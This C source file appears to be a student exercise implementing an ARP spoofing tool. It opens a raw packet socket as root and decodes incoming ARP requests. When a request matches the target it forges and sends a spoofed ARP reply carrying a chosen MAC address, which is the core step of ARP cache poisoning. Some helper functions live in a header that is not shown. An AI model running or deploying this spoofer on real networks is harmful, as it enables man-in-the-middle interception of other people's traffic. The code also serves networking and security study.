#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>
#include "network.h"

static t_result parser(char *av1, char *av2, char *av3, char *av4)
{
	t_result result = { .status = -1 };

	if (parse_ip(av1, &result.spa) != 0)
	{
		fprintf(stderr, "source ip (av[1]) invalid: %s\n", av1);
		return result;
	}
	if (parse_mac(av2, result.sha) != 0)
	{
		fprintf(stderr, "source mac (av[2]) invalid: %s\n", av2);
		return result;
	}
	if (parse_ip(av3, &result.tpa) != 0)
	{
		fprintf(stderr, "target ip (av[3]) invalid: %s\n", av3);
		return result;
	}
	if (parse_mac(av4, result.tha) != 0)
	{
		fprintf(stderr, "target mac (av[4]) invalid: %s\n", av4);
		return result;
	}
	result.status = 0;
	return result;
}

static int decoder(t_arp_frame *frame)
{
	unsigned int	operation = ntohs(frame->arp.oper);
	const char		*operation_name;
	const char		*spa = NULL;
	const char		*tpa = NULL;
	char			spa_buf[INET_ADDRSTRLEN];
	char			tpa_buf[INET_ADDRSTRLEN];

	if (ntohs(frame->arp.ptype) != 0x0800 || ntohs(frame->arp.htype) != 1
		|| frame->arp.hlen != 6 || frame->arp.plen != 4)
	{
		fprintf(stderr, "Unsupported ARP layout: htype=%u ptype=0x%04x hlen=%u plen=%u\n",
				(unsigned)ntohs(frame->arp.htype), (unsigned)ntohs(frame->arp.ptype),
				(unsigned)frame->arp.hlen, (unsigned)frame->arp.plen);
		return -1;
	}

	switch (operation)
	{
		case 1:
			operation_name = "request";
			break;
		case 2:
			operation_name = "reply";
			break;
		default:
			fprintf(stderr, "Unknown operation: %u\n", operation);
			return 0;
	}

	spa = inet_ntop(AF_INET, &frame->arp.spa, spa_buf, sizeof(spa_buf));
	if (!spa)
	{
		fprintf(stderr, "inet_ntop failed for sender IPv4: %s\n", strerror(errno));
		return -1;
	}
	tpa = inet_ntop(AF_INET, &frame->arp.tpa, tpa_buf, sizeof(tpa_buf));
	if (!tpa)
	{
		fprintf(stderr, "inet_ntop failed for target IPv4: %s\n", strerror(errno));
		return -1;
	}
	printf("ARP %s from %s to %s (oper == %u)\n", operation_name, spa, tpa, operation);
	return operation;
}

/*
* Returns 1 when a forged reply was sent (mission done, stop the loop),
* 0 to keep listening and -1 on a send error.
*/
static int	handle_frame(int sockfd, t_arp_frame *frame, int ifindex,
		const t_result *cfg)
{
	t_arp_frame	reply;

	if (decoder(frame) < 0)
		return 0;
	if (!arp_request_matches(frame, cfg))
		return 0;

	printf("Matched target request for our source IP; forging reply.\n");
	build_arp_reply(&reply, cfg);
	if (send_arp_reply(sockfd, ifindex, &reply, cfg) == -1)
		return -1;
	printf("Forged ARP reply sent to target.\n");
	return 1;
}

static int	arp_reader(const t_result *cfg)
{
	int					sockfd;
	int					res;
	ssize_t				data;
	socklen_t			slen;
	struct sockaddr_ll	sll;
	t_arp_frame			frame;

	sockfd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
	if (sockfd == -1)
	{
		fprintf(stderr, "socket failed: %s\n", strerror(errno));
		return -1;
	}
	while (1)
	{
		slen = sizeof(sll);
		data = recvfrom(sockfd, &frame, sizeof(frame), 0,
				(struct sockaddr *)&sll, &slen);
		if (data == -1)
		{
			fprintf(stderr, "recvfrom failed: %s\n", strerror(errno));
			close(sockfd);
			return -1;
		}
		if ((size_t)data < sizeof(frame))
		{
			fprintf(stderr, "Incomplete frame: received %zd bytes, expected %zu\n",
					data, sizeof(frame));
			continue;
		}
		res = handle_frame(sockfd, &frame, sll.sll_ifindex, cfg);
		if (res != 0)
		{
			close(sockfd);
			return (res == 1) ? 0 : -1;
		}
	}
}

int main(int ac, char **av)
{
 	if (ac != 5)
 	{
 		fprintf(stderr, "Usage: %s <source ip> <source mac> <target ip> <target mac>\n", av[0]);
 		return EXIT_FAILURE;
 	}
	if (geteuid() != 0)
	{
		fprintf(stderr, "%s: must be run as root (CAP_NET_RAW required)\n", av[0]);
		return EXIT_FAILURE;
	}

 	char		*src_ip = av[1];
 	char		*src_mac = av[2];
 	char		*target_ip = av[3];
 	char		*target_mac = av[4];
	t_result	local_result;

	local_result = parser(src_ip, src_mac, target_ip, target_mac);
	if (local_result.status == -1)
		return EXIT_FAILURE;

	if (arp_reader(&local_result) == -1)
		return EXIT_FAILURE;

	return EXIT_SUCCESS;
}
